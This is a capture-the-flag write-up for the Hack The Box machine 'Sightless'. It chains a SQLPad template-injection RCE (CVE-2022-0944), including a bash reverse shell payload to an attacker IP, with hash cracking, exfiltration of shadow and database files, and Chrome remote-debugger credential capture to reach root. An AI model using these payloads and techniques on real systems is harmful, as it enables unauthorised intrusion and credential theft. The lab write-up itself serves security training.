# Sightless - Easy

```sh
sudo vim /etc/hosts
# add sightless.htb

nmap -T4 -p- -A -Pn -v sightless.htb
# TCP scan

sudo nmap -sU -Pn -v sightless.htb
# UDP scan
```

* open ports & services:

    * 21/tcp - ftp
    * 22/tcp - ssh - OpenSSH 8.9p1 Ubuntu 3ubuntu0.10
    * 80/tcp - http - nginx 1.18.0

* we can try to log into the FTP service as 'anonymous', but it does not work

* the webpage is for a company that provides database & server management solutions

* we have an email address 'sales@sightless.htb'; we can check the source code for any outgoing links

* the webpage mentions a few services - one of the services is SQLPad, and links to a subdomain 'sqlpad.sightless.htb' - we can update this in ```/etc/hosts```

* SQLPad is described as a webapp for connecting to SQL servers

* the webpage also contains a link for Froxlor, but it leads to the external website - we can ignore it for now

* navigating to the SQLPad page leads to 'http://sqlpad.sightless.htb/queries/new' - we have a text editor view to enter SQL queries

* there are also options to create/manage connections, view history, check accessed connections, and view info about the software

* checking the 'about' option shows SQLPad version 6.10.0, and [the GitHub link](https://github.com/sqlpad/sqlpad)

* Googling for exploits associated with SQLPad 6.10.0 show results for [CVE-2022-0944 - a RCE exploit affecting the connection test endpoint](https://nvd.nist.gov/vuln/detail/CVE-2022-0944)

* the results also lead to the [bug bounty page for CVE-2022-0944](https://huntr.com/bounties/46630727-d923-4444-a421-537ecd63e7fb) - this contains a POC for the exploit so we can test it out:

    * set up a listener for pings - ```sudo tcpdump -i tun0 icmp```
    
    * in SQLPad, navigate to Connections > Add Connection - choose MySQL as driver

    * in the 'Database' form field, enter the payload ```{{ process.mainModule.require('child_process').exec('ping -c 3 10.10.14.200') }}```

    * if we click on the 'test' option, we get an error "connect ECONNREFUSED 127.0.0.1:3306"

    * we do not get any ICMP packets on our ```tcpdump``` listener

* the payload does not seem to work with the given command execution payload

* as an alternative option, we can try to write to a script and execute it using ```bash``` in our payload:

    * in SQLPad, navigate to Connections > Add Connection - choose MySQL as driver

    * in the 'Database' form field, first enter the payload ```{{ process.mainModule.require('child_process').exec('echo "#!/bin/bash\nbash -i >& /dev/tcp/10.10.14.200/6767 0>&1" > /tmp/test.sh') }}```

    * if we click on the 'test' option, we get the same error as before - "connect ECONNREFUSED 127.0.0.1:3306"

    * next, setup listener using ```nc -nvlp 6767```

    * now, we can try executing the script on target with the payload ```{{ process.mainModule.require('child_process').exec('/bin/bash /tmp/test.sh') }}```

    * this works and we get a shell as 'root'

* in the reverse shell:

    ```sh
    id
    # root

    hostname
    # random 8-char name
    # suggesting that this could be a Docker container

    pwd
    # '/var/lib/sqlpad'

    ls -la
    # we have a file 'sqlpad.sqlite'

    ls -la /
    # '.dockerenv' in root dir

    ls -la /home
    # we have users 'michael' and 'node'

    ls -la /home/michael
    # no interesting files

    ls -la /home/node
    # no interesting files

    ls -la /root
    # nothing useful
    ```

* as we are in a Docker container, firstly we can test if we are in a privileged container or not:

    ```sh
    cat /proc/1/status | grep -i "seccomp"
    # this gives a non-zero value in output
    # which means we are in a non-privileged container
    ```

* as it is a non-privileged container, we need to check for other privesc vectors

* firstly, we can check the '.sqlite' file in current directory - transfer it to attacker:

    ```sh
    # on target

    cat sqlpad.sqlite | base64 -w 0; echo
    # copy base64 content

    md5sum sqlpad.sqlite
    # check MD5 hash
    ```

    ```sh
    # on attacker

    echo -n "<base64-encoded content>" | base64 -d > sqlpad.sqlite

    md5sum sqlpad.sqlite
    # verify MD5 hash

    sqlitebrowser sqlpad.sqlite
    # view the SQLite file
    ```

* checking the 'sqlpad.sqlite' file, we have a 'users' table - this gives us two usernames 'admin' and 'john'

* there is a passhash entry for only 'admin' user - "$2a$10$cjbITibC.4BQQKJ8NOBUv.p0bG2n8t.RIIKRysR6pZnxquAWsLFcC"

* we can try to crack the hash - hash identifier tools show that it is a bcrypt hash, so ```hashcat``` mode 3200 can be used:

    ```sh
    # paste hash
    vim adminhash

    hashcat -a 0 -m 3200 adminhash /usr/share/wordlists/rockyou.txt
    # try to crack bcrypt hash
    ```

* ```hashcat``` cracks the hash to give the password 'admin' - which indicates default creds 'admin:admin'

* as we are root, we can check for any others hashes specifically for the users in ```/etc/passwd``` & ```/etc/shadow```:

    ```sh
    cat /etc/passwd
    # shows users 'michael' and 'node'

    cat /etc/shadow
    # contains hashes for 'root' and 'michael'
    ```

* the ```/etc/shadow``` file contains hashes for the users 'root' and 'michael' - we can try to crack both of them

* hash identifier tools show that it uses the 'sha512crypt $6$ hash format' - which corresponds to ```hashcat``` mode 1800

* we can try cracking these hashes as well:

    ```sh
    vim shadowhashes
    # paste both hashes

    hashcat -a 0 -m 1800 shadowhashes /usr/share/wordlists/rockyou.txt
    # crack sha512crypt hashes
    ```

* ```hashcat``` works and we get the plaintext passwords for both users, giving us possible creds 'root:blindside' and 'michael:insaneclownposse'

* we can try SSHing to the target using these creds:

    ```sh
    ssh michael@sightless.htb
    # the password 'insaneclownposse' works

    ls -la

    cat user.txt
    # user flag

    sudo -l
    # does not work

    ls -la /home
    # we have another user 'john'

    ls -la /home/john
    # no read access
    ```

* we can try enumeration using ```linpeas.sh``` - fetch script from attacker:

    ```sh
    wget http://10.10.14.200:8000/linpeas.sh

    chmod +x linpeas.sh

    ./linpeas.sh
    ```

* findings from ```linpeas```:

    * Linux version 5.15.0-119-generic, Ubuntu 22.04.4
    
    * non-default processes for user 'john', such as ```/usr/bin/python3 /home/john/automation/administration.py``` and ```/home/john/automation/chromedriver --port=42277``` are highlighted

    * non-default process with ```--remote-debugging-port``` option flagged found - ```/opt/google/chrome/chrome --allow-pre-commit-input --disable-background-networking --disable-client-side-phishing-detection --disable-default-apps --disable-dev-shm-usage --disable-hang-monitor --disable-popup-blocking --disable-prompt-on-repost --disable-sync --enable-automation --enable-logging --headless --log-level=0 --no-first-run --no-sandbox --no-service-autorun --password-store=basic --remote-debugging-port=0 --test-type=webdriver --use-mock-keychain --user-data-dir=/tmp/.org.chromium.Chromium.IExef8 data:```
    
    * processes also list the node process ```node /usr/app/server.js``` - likely running the Node web app found earlier
    
    * local-only listeners running on multiple ports - 41261, 45517, 42277, 8080, 3000
    
    * Apache config files under ```/etc/apache2/sites-enabled``` lists a few additional subdomains - 'admin.sightless.htb' mapped to ```/var/www/html/froxlor```, and 'web1.sightless.htb' mapped to ```/var/customers/webs/web1```, with a directory ```/var/customers/webs/web1/goaccess``` mentioned

    * config files also mention that the 'admin.sightless.htb' webpage is running locally on port 8080
    
    * the ```/var/customers/webs/web1/goaccess/``` directory has an 'authuserfile' mapped to it - ```/etc/apache2/froxlor-htpasswd/1-666d99c49b2986e75ed93e591b7eb6c8.htpasswd``` - for basic auth

* to check the admin webpage on port 8080, we can use port forwarding:

    ```sh
    # on attacker

    ssh -L 1234:localhost:8080 michael@sightless.htb
    ```

* we can now access the webpage on attacker 'localhost:1234' - accessing this page gives us the error "domain not configured"

* if we update the domain 'admin.sightless.htb' for localhost instead of target in ```/etc/hosts``` - then we can access the webpage at 'http://admin.sightless.htb:1234'

* the webpage leads to a login form for Froxlor

* we can try using common/default creds for Froxlor, as well as re-using creds enumerated so far - but it does not work

* attempting for any known exploits associated with Froxlor login bypasses, like CVE-2024-34070, do not work

* checking the non-default processes found earlier, with the Chrome automation script and the remote debugger set, it is possible we can check that for privesc

* searching for [exploit tricks with webapps having the chrome debugger set](https://exploitnotes.org/exploit/linux/privilege-escalation/chrome-remote-debugger), we have a possible way of finding sensitive data in browser debug mode

* in this case, ```--remote-debugging-port``` is set to 0, which means a random port

* as there are multiple local-only listeners, we can forward all the high ports and check for each of them:

    ```sh
    # on attacker

    ssh -L 127.0.0.1:41261:127.0.0.1:41261 -L 127.0.0.1:45517:127.0.0.1:45517 -L 127.0.0.1:42277:127.0.0.1:42277 michael@sightless.htb
    # local forwarding of multiple ports
    ```

* now for interacting with the remote debugger, open the Chrome/Chromium browser, and navigate to 'chrome://inspect/#devices' - which opens the DevTools device debug panel

* here, we can select the 'Configure' option for 'Discover network targets', where we can enter these URLs - 'localhost:41261', 'localhost:45517', 'localhost:42277' - save the changes

* immediately, we see a few URLs are listed under the 'remote target' option - we can see the URLs are for the Froxlor panel - and the URLs keep changing

* if we click on the 'Inspect' option to inspect the login page activity, it opens a new page for the remote target, and shows an automated login/logout for the Froxlor webpage

* as the logs keep changing, we can enable the 'Preserve Log' option to save logs, and toggle the 'record'/'stop' option in the 'Network' option of 'DevTools' once we have enough login attempts saved

* next, we can view the 'Payload' option for the saved files

* the 'index.php' files after login have the payload saved - which gives us the creds 'admin:ForlorfroxAdmin'

* if we try these creds in the Froxlor page at 'http://admin.sightless.htb:1234', it works and we are able to access the Froxlor panel now

* checking the dashboard panel shows it is mapped for 1 customer - the admin user 'web1' with email 'john@sightless.htb'

* the domain name 'web1.sightless.htb' is also mentioned here

* checking the customer info shows we have an edit option for the user 'web1' - using this option shows that we can set a new password for this user, which is currently set as empty

* using the random password recommendation, we set the creds to 'web1:ilrGIymdec' - we can logout from the admin view and login to Froxlor as 'web1' now

* logging in shows a different view, and we have a FTP section available now - this shows FTP is active

* we have an option to edit the user account & set the password in this view too - so we can set another random password like 'web1:wvutbpnBlO'

* as port 21 is open, we can try logging in as 'web1':

    ```sh
    # on attacker

    ftp web1@sightless.htb
    # SSL TLS error
    ```

* trying to use FTP gives us the error "550 SSL/TLS required on the control channel" even before entering creds

* we need to use FTPS (FTP over TLS) to connect to this FTP server - we can use FTP clients like FileZilla, or use tools like ```lftp```

* in FileZilla, we can try using the creds 'web1:ilrGIymdec' but it does not work

* we can try using the creds created in the latter webpage - 'web1:wvutbpnBlO' - and it works

* in the directory listing, we have access to a folder 'goaccess' - this has a nested folder 'backup', which contains the file 'Database.kdb' - we can download this

* Google shows that '.kdb' files refer to KeePass 1.x password database files - we can try to crack this using ```keepass2john```:

    ```sh
    keepass2john Database.kdb > dbhash

    less dbhash
    # verify hash has been stored correctly

    john --wordlist=/usr/share/wordlists/rockyou.txt dbhash
    # this works
    ```

* ```john``` cracks the hash and gives us the cleartext 'bulldogs' for the Keepass DB file

* we can open the DB file in KeePass - using ```keepassxc```

* opening the DB file gives us the SSH creds 'root:q6gnLTB74L132TMdFCpK', but there's also an attachment icon for the entry

* the attachment, which can be viewed in the advanced section, shows a file 'id_rsa' - we can download it

* we can try to login as root now:

    ```sh
    chmod 600 id_rsa

    ssh -i id_rsa root@sightless.htb
    # this gives an error for loading key
    ```

* we get an error during SSH login - 'Load key "id_rsa": error in libcrypto' - Googling shows it is due to parsing errors, and we can try fixing it:

    ```sh
    dos2unix id_rsa
    # to fix line endings

    ssh -i id_rsa root@sightless.htb
    # does not work

    sed -i -e '$a\' id_rsa
    # to add missing newline at end of file

    ssh -i id_rsa root@sightless.htb
    # this time it works

    cat root.txt
    # root flag
    ```
